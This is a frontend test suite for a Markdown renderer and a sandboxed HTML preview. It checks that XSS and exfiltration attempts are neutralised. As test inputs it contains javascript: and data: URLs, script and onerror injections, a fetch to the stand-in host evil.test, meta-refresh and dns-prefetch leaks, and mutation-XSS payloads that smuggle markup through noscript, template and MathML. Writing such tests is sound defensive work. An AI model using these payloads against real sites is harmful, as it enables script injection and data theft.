import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { describe, expect, it, onTestFinished, vi } from "vitest";
import indexHtml from "../../index.html?raw";
import { SafeMarkdown, sanitizeMarkdownUrl } from "./SafeMarkdown";
import { buildSandboxedHtmlSrcDoc } from "./SandboxedHtmlPreview";

/** The sources of each directive in the one CSP of an HTML document. */
function readCsp(html: string): Record<string, string[]> {
  const policies = Array.from(
    new DOMParser()
      .parseFromString(html, "text/html")
      .querySelectorAll('meta[http-equiv="Content-Security-Policy" i]'),
  );
  expect(policies).toHaveLength(1);
  return Object.fromEntries(
    policies[0]!
      .getAttribute("content")!
      .split(";")
      .map((directive) => directive.trim().split(/\s+/))
      .filter(([name]) => name)
      .map(([name, ...sources]) => [name!.toLowerCase(), sources]),
  );
}

describe("SafeMarkdown", () => {
  it("renders headings, inline formatting, lists, blockquotes, and valid http(s) links safely", () => {
    const markdown = [
      "## Summary",
      "",
      "Check **bold**, *italic*, and `inline_code` with [Docs](https://example.org/docs).",
      "",
      "> Quoted policy note",
      "",
      "- First item",
      "- Second item",
      "",
      "1. Step one",
      "2. Step two",
    ].join("\n");

    render(<SafeMarkdown content={markdown} />);

    expect(
      screen.getByRole("heading", { level: 2, name: "Summary" }),
    ).toBeInTheDocument();
    expect(screen.getByText("bold").tagName).toBe("STRONG");
    expect(screen.getByText("italic").tagName).toBe("EM");
    expect(screen.getByText("inline_code").tagName).toBe("CODE");

    const link = screen.getByRole("link", { name: "Docs" });
    expect(link).toHaveAttribute("href", "https://example.org/docs");
    expect(link).toHaveAttribute("rel", "noopener noreferrer");
    expect(link).toHaveAttribute("target", "_blank");

    expect(screen.getByText("Quoted policy note")).toBeInTheDocument();
    expect(screen.getByText("First item")).toBeInTheDocument();
    expect(screen.getByText("Step two")).toBeInTheDocument();
  });

  it("blocks javascript:, data:, and credentialed URLs and never executes raw HTML", () => {
    const markdown = [
      'Raw HTML: <img src=x onerror="alert(1)"><script>alert(2)</script>',
      "Unsafe JS: [Click me](javascript:alert(1))",
      "Unsafe Data: [Payload](data:text/html,<script>alert(1)</script>)",
      "Unsafe Creds: [Creds](https://user:pass@example.org/)",
      "Safe HTTP: [Local](http://localhost:8080/healthz)",
    ].join("\n\n");

    const { container } = render(<SafeMarkdown content={markdown} />);

    expect(container.querySelector("script")).toBeNull();
    expect(container.querySelector("img")).toBeNull();
    expect(screen.queryByRole("link", { name: "Click me" })).toBeNull();
    expect(screen.queryByRole("link", { name: "Payload" })).toBeNull();
    expect(screen.queryByRole("link", { name: "Creds" })).toBeNull();

    expect(screen.getByText("Click me")).toBeInTheDocument();
    expect(screen.getByText("Payload")).toBeInTheDocument();
    expect(screen.getByText("Creds")).toBeInTheDocument();

    const safeLink = screen.getByRole("link", { name: "Local" });
    expect(safeLink).toHaveAttribute("href", "http://localhost:8080/healthz");

    expect(sanitizeMarkdownUrl("javascript:alert(1)")).toBeNull();
    expect(sanitizeMarkdownUrl("data:text/plain;base64,SGVsbG8=")).toBeNull();
    expect(sanitizeMarkdownUrl("vbscript:msgbox(1)")).toBeNull();
    expect(sanitizeMarkdownUrl("https://example.org/path")).toBe(
      "https://example.org/path",
    );
  });

  it("renders fenced code blocks with language badge, copy success, and copy failure feedback", async () => {
    const user = userEvent.setup();
    const writeText = vi.fn(async () => undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });

    const markdown = "```ts\nconst answer = 42;\nconsole.log(answer);\n```";
    render(<SafeMarkdown content={markdown} />);

    expect(screen.getByText("ts")).toBeInTheDocument();
    expect(screen.getByText(/const answer = 42;/)).toBeInTheDocument();

    const copyBtn = screen.getByRole("button", { name: "Copy" });
    await user.click(copyBtn);
    expect(writeText).toHaveBeenCalledWith(
      "const answer = 42;\nconsole.log(answer);",
    );
    expect(
      await screen.findByRole("button", { name: "Copied" }),
    ).toBeInTheDocument();

    writeText.mockRejectedValueOnce(new Error("permission denied"));
    await user.click(screen.getByRole("button", { name: "Copied" }));
    expect(
      await screen.findByRole("button", { name: "Copy failed" }),
    ).toBeInTheDocument();
  });

  it("terminates safely on mid-stream headings, rich code fences, nested backticks, and pathological bracket strings", () => {
    // Previously caused an infinite loop on "# ", "## ", ```ts title="a.ts", ```c#, ````md
    const cases = [
      "# ",
      "## ",
      '```ts title="a.ts"\nconst x = 1;\n```',
      "```c#\nConsole.WriteLine(1);\n```",
      "````md\n```ts\ninner()\n```\n````",
    ];

    for (const input of cases) {
      const { unmount } = render(<SafeMarkdown content={input} />);
      unmount();
    }

    render(
      <SafeMarkdown
        content={'```ts title="a.ts"\nexport const n = 1;\n```\n\n````md\n```js\n1+1\n```\n````'}
      />,
    );
    expect(screen.getByText("ts")).toBeInTheDocument();
    expect(screen.getByText("export const n = 1;")).toBeInTheDocument();
    expect(screen.getByText("md")).toBeInTheDocument();
    expect(screen.getByText(/```js/)).toBeInTheDocument();

    // Pathological repeated '[' should complete quickly without quadratic ReDoS.
    const start = performance.now();
    const adversarial = "[".repeat(4_000) + "a](https://example.org)";
    const { unmount } = render(<SafeMarkdown content={adversarial} />);
    const elapsedMs = performance.now() - start;
    expect(elapsedMs).toBeLessThan(500);
    unmount();
  });

  it("preserves unquoted snake_case identifiers while still rendering standalone underscore emphasis", () => {
    render(
      <SafeMarkdown
        content="Set chat_autonomy_mode on agent_chat_sessions (and foo__bar__baz), with _italic_ and __bold__."
      />,
    );

    expect(
      screen.getByText(/chat_autonomy_mode on agent_chat_sessions/),
    ).toBeInTheDocument();
    expect(screen.getByText(/foo__bar__baz/)).toBeInTheDocument();
    expect(screen.getByText("italic").tagName).toBe("EM");
    expect(screen.getByText("bold").tagName).toBe("STRONG");
  });

  it("does not treat single-line triple-backtick prose as an unclosed fenced code block and renders horizontal rules", () => {
    const { container } = render(
      <SafeMarkdown
        content={"```inline_token```\n\n---\n\nFollowing paragraph stays outside code block."}
      />,
    );

    expect(container.querySelector("hr.md-hr")).toBeInTheDocument();
    expect(
      screen.getByText("Following paragraph stays outside code block.").tagName,
    ).toBe("P");
  });

  it("renders full GFM tables, task lists, strikethrough, autolinks, and blocks unsafe image schemes", () => {
    const md = [
      "| Service | Status |",
      "| --- | --- |",
      "| API | **Healthy** |",
      "| Worker | ~~Degraded~~ |",
      "",
      "- [x] Deploy build",
      "- [ ] Run smoke tests",
      "",
      "Docs: https://example.org/docs",
      "",
      "![Bad img](javascript:alert(1))",
    ].join("\n");

    const { container } = render(<SafeMarkdown content={md} />);

    expect(container.querySelector("table.md-table")).toBeInTheDocument();
    expect(screen.getByText("Service").tagName).toBe("TH");
    expect(screen.getByText("Healthy").tagName).toBe("STRONG");
    expect(screen.getByText("Degraded").tagName).toBe("DEL");

    const checkboxes = container.querySelectorAll('input[type="checkbox"]');
    expect(checkboxes).toHaveLength(2);
    expect((checkboxes[0] as HTMLInputElement).checked).toBe(true);
    expect((checkboxes[1] as HTMLInputElement).checked).toBe(false);

    const autolink = screen.getByRole("link", {
      name: "https://example.org/docs",
    });
    expect(autolink).toHaveAttribute("href", "https://example.org/docs");
    expect(autolink).toHaveAttribute("rel", "noopener noreferrer");

    expect(container.querySelector("img")).toBeNull();
    expect(screen.getByText("Bad img")).toBeInTheDocument();
  });

  it("renders HTML/SVG visual blocks in an opaque-origin sandboxed iframe with strict CSP and Preview/Code toggle", async () => {
    const user = userEvent.setup();
    const htmlVisual = [
      "```html-preview",
      "<style>body { color: var(--foreground); }</style>",
      '<svg width="100" height="40"><rect width="100" height="40" /></svg>',
      "```",
    ].join("\n");

    const { unmount: unmountFirst } = render(
      <SafeMarkdown content={htmlVisual} />,
    );

    // Defaults to Preview when not streaming.
    const iframe = screen.getByTitle(
      "Sandboxed HTML visualization",
    ) as HTMLIFrameElement;
    expect(iframe.tagName).toBe("IFRAME");
    expect(iframe.getAttribute("sandbox")).toBe("allow-scripts");
    expect(iframe.getAttribute("sandbox")).not.toContain("allow-same-origin");
    expect(iframe.getAttribute("sandbox")).not.toContain("allow-top-navigation");
    expect(iframe.getAttribute("sandbox")).not.toContain("allow-forms");
    expect(iframe.getAttribute("sandbox")).not.toContain("allow-popups");
    expect(iframe.getAttribute("referrerpolicy")).toBe("no-referrer");

    const srcDoc = iframe.getAttribute("srcdoc") ?? "";
    const csp = readCsp(srcDoc);
    expect(csp).toMatchObject({
      "default-src": ["'none'"],
      "script-src": ["'unsafe-inline'"],
      "style-src": ["'unsafe-inline'"],
      "base-uri": ["'none'"],
      "form-action": ["'none'"],
    });
    // Whatever else it allows has to be part of the document already.
    const localSources = ["'none'", "'unsafe-inline'", "data:", "blob:"];
    for (const source of Object.values(csp).flat()) {
      expect(localSources).toContain(source);
    }
    expect(srcDoc).toContain("--background:");
    expect(srcDoc).toContain("--chart-1:");

    // Toggle Preview -> Code -> Preview.
    await user.click(screen.getByRole("button", { name: "Code" }));
    expect(
      screen.queryByTitle("Sandboxed HTML visualization"),
    ).not.toBeInTheDocument();
    expect(screen.getByText(/<svg width="100"/)).toBeInTheDocument();

    await user.click(screen.getByRole("button", { name: "Preview" }));
    expect(
      screen.getByTitle("Sandboxed HTML visualization"),
    ).toBeInTheDocument();

    unmountFirst();

    // Cleanly mount fresh streaming instance to verify default mode, then transition to non-streaming
    // without remounting and flip automatically to Preview.
    const streamed = render(
      <SafeMarkdown
        content={"```html\n<!doctype html><html><body>Streamed</body></html>\n```"}
        isStreaming
      />,
    );
    expect(streamed.getByText(/Streamed/)).toBeInTheDocument();
    expect(
      streamed.queryByTitle("Sandboxed HTML visualization"),
    ).not.toBeInTheDocument();

    streamed.rerender(
      <SafeMarkdown
        content={"```html\n<!doctype html><html><body>Streamed</body></html>\n```"}
        isStreaming={false}
      />,
    );
    expect(
      streamed.getByTitle("Sandboxed HTML visualization"),
    ).toBeInTheDocument();
    streamed.unmount();
  });

  it("hardens buildSandboxedHtmlSrcDoc against comment CSP bypasses, untrusted meta/base tags, and $ replacement tokens", () => {
    const hostile =
      '<!-- <html><head> --><base href="https://evil.test/"><meta http-equiv="Content-Security-Policy" content="default-src *"><script>fetch("https://evil.test"); const x = "$&$1";</script><p>Price: $&</p>';
    const srcDoc = buildSandboxedHtmlSrcDoc(hostile, "sbx_sec_1", {
      "--background": "#1f1e1c",
      "--foreground": "#f5f4f0",
    });

    const parsed = new DOMParser().parseFromString(srcDoc, "text/html");
    const headChildren = Array.from(parsed.head.children);
    expect(headChildren[0]?.tagName).toBe("META");
    expect(headChildren[0]?.getAttribute("charset")).toBe("utf-8");
    expect(headChildren[1]?.tagName).toBe("META");
    expect(headChildren[1]?.getAttribute("http-equiv")).toBe(
      "Content-Security-Policy",
    );
    expect(headChildren[1]?.getAttribute("content")).toContain(
      "default-src 'none'",
    );
    expect(headChildren[2]?.outerHTML).toBe(
      '<meta http-equiv="x-dns-prefetch-control" content="off">',
    );
    expect(headChildren[3]?.tagName).toBe("STYLE");

    // Untrusted <base> and attacker CSP meta must be completely stripped.
    expect(parsed.querySelectorAll("base")).toHaveLength(0);
    const allCspMetas = Array.from(
      parsed.querySelectorAll("meta[http-equiv]"),
    ).filter(
      (m) =>
        (m.getAttribute("http-equiv") ?? "").toLowerCase() ===
        "content-security-policy",
    );
    expect(allCspMetas).toHaveLength(1);

    // Literal `$&` / `$1` preserved without String.replace corruption.
    expect(srcDoc).toContain('const x = "$&$1";');
    expect(srcDoc).toContain("<p>Price: $&amp;</p>");
    // Height measurement script must measure body only (never docEl.scrollHeight) so visuals can shrink.
    expect(srcDoc).not.toContain("docEl.scrollHeight");
  });

  it("strips every http-equiv meta an HTML preview brings along", () => {
    const srcDoc = buildSandboxedHtmlSrcDoc(
      [
        '<meta http-equiv="refresh" content="0;url=https://evil.test/?leak">',
        '<meta name="author" content="An agent">',
        '<p>Report</p><div><META HTTP-EQUIV=" Refresh " content="5"></div>',
        '<meta http-equiv="x-dns-prefetch-control" content="on">',
      ].join(""),
      "sbx_sec_2",
      {},
    );

    const parsed = new DOMParser().parseFromString(srcDoc, "text/html");
    expect(
      Array.from(parsed.querySelectorAll("meta[http-equiv]"), (meta) =>
        meta.getAttribute("http-equiv"),
      ),
    ).toEqual(["Content-Security-Policy", "x-dns-prefetch-control"]);
    // The preview's own opt-out, not the opt-in it brought along.
    expect(
      parsed
        .querySelector('meta[http-equiv="x-dns-prefetch-control"]')
        ?.getAttribute("content"),
    ).toBe("off");
    expect(srcDoc).not.toContain("evil.test");
    expect(parsed.querySelector('meta[name="author"]')).not.toBeNull();
    expect(parsed.querySelector("p")?.textContent).toBe("Report");
  });

  it("strips every link an HTML preview brings along, which could look up a host name", () => {
    const srcDoc = buildSandboxedHtmlSrcDoc(
      [
        '<head><link rel="dns-prefetch" href="//head.evil.test"></head>',
        '<p>Report <a href="#details">details</a></p>',
        '<div><LINK REL="preconnect" HREF="https://body.evil.test"></div>',
        '<template><link rel="dns-prefetch" href="//template.evil.test"></template>',
        '<svg><link rel="dns-prefetch" href="//svg.evil.test"></link></svg>',
      ].join(""),
      "sbx_sec_links",
      {},
    );

    expect(srcDoc).not.toMatch(/<link/i);
    expect(srcDoc).not.toContain("evil.test");
    expect(srcDoc).toContain('<p>Report <a href="#details">details</a></p>');
  });

  it.each([
    [
      "a noscript",
      '<body><noscript><p title="</noscript><meta http-equiv=refresh content=0;url=https://evil.test>">x</p></noscript>',
    ],
    [
      "a noscript in the head",
      '<head><noscript><style title="</noscript><base href=https://evil.test>"></style></noscript></head>',
    ],
    [
      "a noscript in a template",
      '<template><noscript><p title="</noscript></template><meta http-equiv=refresh content=0;url=https://evil.test>"></p></noscript></template>',
    ],
    [
      "nested templates",
      '<template shadowrootmode="open"><template><base href="https://evil.test"></template></template>',
    ],
    [
      "an SVG template",
      '<svg><template><base href="https://evil.test"></base></template></svg>',
    ],
    [
      "a MathML template",
      '<math><template><base href="https://evil.test"></base></template></math>',
    ],
  ])("leaves no markup hidden in %s for the preview to find", (_where, hidden) => {
    const srcDoc = buildSandboxedHtmlSrcDoc(
      `${hidden}<p>Report</p>`,
      "sbx_sec_3",
      {},
    );

    // Neither as markup nor as text that another parser could take for markup.
    expect(srcDoc).not.toContain("evil.test");
    expect(srcDoc).not.toMatch(/<\/?noscript/i);
    expect(srcDoc).toContain("<p>Report</p>");
  });

  /** What an HTML preview contains once the browser has parsed it, besides what is added to it. */
  function parsePreview(code: string) {
    const srcDoc = buildSandboxedHtmlSrcDoc(code, "sbx_sec_4", {});
    const doc = new DOMParser().parseFromString(srcDoc, "text/html");
    const added = Array.from(doc.head.children).slice(0, 4);
    expect(added.map((el) => el.tagName)).toEqual([
      "META",
      "META",
      "META",
      "STYLE",
    ]);
    for (const el of added) el.remove();
    return { srcDoc, doc };
  }
  const untrusted = "meta[http-equiv], base, link, noscript, iframe";
  const dnsPrefetch = '<link rel="dns-prefetch" href="//evil.test">';

  it.each([
    [
      "a frame with a document of its own",
      `<iframe srcdoc='${dnsPrefetch}'></iframe>`,
    ],
    [
      "a frame in a frame",
      `<div><IFRAME srcdoc="<iframe srcdoc='${dnsPrefetch.replaceAll('"', "&quot;")}'></iframe>"></IFRAME></div>`,
    ],
    [
      "a frame in a template",
      `<template><iframe srcdoc='${dnsPrefetch}'></iframe></template>`,
    ],
    ["MathML", `<math>${dnsPrefetch}</link><mi>x</mi></math>`],
    [
      "an attribute with a tag's end in it",
      `<link title="a > b" rel="dns-prefetch" href="//evil.test"><p title="a > b">Chart</p>`,
    ],
    [
      "a tag that takes in the next one",
      `<link rel="dns-prefetch" href="//evil.test" <b>Chart</b>`,
    ],
    [
      "a tag that never ends",
      `<p>Chart</p><link rel="dns-prefetch" href="//evil.test"`,
    ],
    [
      "a tag whose attribute never ends",
      `<p>Chart</p><link rel="dns-prefetch" href="//evil.test`,
    ],
  ])("strips what could look up a host name from %s", (_where, hidden) => {
    const { srcDoc, doc } = parsePreview(`<p>Report</p>${hidden}`);
    expect(doc.querySelectorAll(untrusted)).toHaveLength(0);
    expect(srcDoc).not.toContain("evil.test");
    expect(doc.querySelector("p")?.textContent).toBe("Report");
  });

  // In each, the text of a <style> turns into markup once it is parsed a second time.
  const mutations = [
    [
      "a table",
      `<math><mtext><table><mglyph><style><p>${dnsPrefetch}`,
    ],
    [
      "a table and a comment",
      '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;link rel=dns-prefetch href=//evil.test&gt;">',
    ],
    [
      "nested forms",
      `<form><math><mtext></form><form><mglyph><style></math>${dnsPrefetch}`,
    ],
    [
      "nested forms and a frame",
      `<form><math><mtext></form><form><mglyph><style></math><iframe srcdoc='${dnsPrefetch}'></iframe>`,
    ],
    [
      // The attribute is open until the first quote of the script that is added at the end.
      "a tag that only ends in what is added",
      '<math><mtext><table><mglyph><style><p><link rel=dns-prefetch href=//evil.test title="',
    ],
  ] as const;

  it.each(mutations)(
    "finds no markup that only shows when it is parsed again, with %s",
    (_how, hidden) => {
      const drawing =
        '<svg viewBox="0 0 10 10"><style>.bar > rect { fill: red; }</style><g class="bar"><rect width="4" height="4"></rect></g></svg>';
      const { srcDoc, doc } = parsePreview(
        `<p>Report</p>${drawing}${hidden}`,
      );
      expect(doc.querySelectorAll(untrusted)).toHaveLength(0);
      expect(srcDoc).not.toContain("evil.test");
      // What has nothing to do with it stays.
      expect(doc.querySelector("p")?.textContent).toBe("Report");
      expect(doc.querySelector("svg > style")?.textContent).toBe(
        ".bar > rect { fill: red; }",
      );
      expect(doc.querySelector("svg .bar > rect")).not.toBeNull();
    },
  );

  it("keeps formulas and drawings that hide nothing", () => {
    const formula =
      "<math><mfrac><mi>x</mi><mtext>total</mtext></mfrac></math>";
    const drawing =
      '<svg viewBox="0 0 10 10"><style>.bar { fill: red; }</style><rect class="bar"></rect></svg>';
    const { srcDoc } = parsePreview(formula + drawing);
    expect(srcDoc).toContain(formula);
    expect(srcDoc).toContain(drawing);
  });

  it("shows a preview as text when something turns up however often it is parsed", () => {
    const RealParser = DOMParser;
    let parses = 0;
    vi.stubGlobal(
      "DOMParser",
      class {
        parseFromString(html: string, type: DOMParserSupportedType) {
          parses += 1;
          const doc = new RealParser().parseFromString(html, type);
          if (!html.startsWith("<pre>")) doc.body.append(doc.createElement("link"));
          return doc;
        }
      },
    );
    onTestFinished(() => void vi.unstubAllGlobals());
    const srcDoc = buildSandboxedHtmlSrcDoc(
      `<p>Report</p>${dnsPrefetch}`,
      "sbx_sec_5",
      {},
    );
    expect(parses).toBeLessThan(10);
    vi.unstubAllGlobals();

    const doc = new DOMParser().parseFromString(srcDoc, "text/html");
    expect(doc.querySelectorAll("link")).toHaveLength(0);
    expect(doc.querySelector("pre")?.textContent).toBe(
      `<p>Report</p>${dnsPrefetch}`,
    );
    expect(readCsp(srcDoc)["default-src"]).toEqual(["'none'"]);
  });

  it("links to images instead of loading them", () => {
    const { container } = render(
      <SafeMarkdown
        content={[
          "![Build chart](https://img.example.org/c.png?d=secret)",
          "![](http://cdn.example.net:8080/pixel.gif)",
          `![Own origin](${window.location.origin}/api/v1/auth/me)`,
          "![By reference][chart]",
          "",
          "[chart]: https://ref.example.org/r.png",
        ].join("\n")}
      />,
    );

    expect(
      container.querySelectorAll("img, picture, source, object, embed"),
    ).toHaveLength(0);
    expect(container.innerHTML).not.toMatch(/\ssrc(set)?=|url\(/i);
    const link = screen.getByRole("link", {
      name: "Build chart (img.example.org)",
    });
    expect(link).toHaveAttribute(
      "href",
      "https://img.example.org/c.png?d=secret",
    );
    expect(link).toHaveAttribute("rel", "noopener noreferrer");
    expect(link).toHaveAttribute("target", "_blank");
    for (const name of [
      "Image (cdn.example.net:8080)",
      `Own origin (${window.location.host})`,
      "By reference (ref.example.org)",
    ]) {
      expect(screen.getByRole("link", { name })).toBeInTheDocument();
    }
  });

  it("names a linked image without nesting links or naming another host", () => {
    const consoleError = vi.spyOn(console, "error");
    render(
      <SafeMarkdown content="[![Build status](https://img.example.org/b.svg)](https://ci.example.org/runs)" />,
    );

    const link = screen.getByRole("link", { name: "Build status" });
    expect(link).toHaveAttribute("href", "https://ci.example.org/runs");
    expect(link).not.toHaveTextContent("img.example.org");
    expect(screen.getAllByRole("link")).toHaveLength(1);
    // React reports links inside links.
    expect(consoleError).not.toHaveBeenCalled();
    consoleError.mockRestore();
  });
});

describe("app content security policy", () => {
  it("keeps previews in place and remote content out", () => {
    const csp = readCsp(indexHtml);
    expect(csp).toMatchObject({
      "default-src": ["'self'"],
      // Governs navigation too: a preview could otherwise carry data out in a URL.
      "frame-src": ["'none'"],
      "object-src": ["'none'"],
      "base-uri": ["'none'"],
      "img-src": ["'self'", "data:", "blob:"],
    });
    expect(csp["script-src"]).toEqual(["'self'", "'unsafe-inline'"]);
  });
});
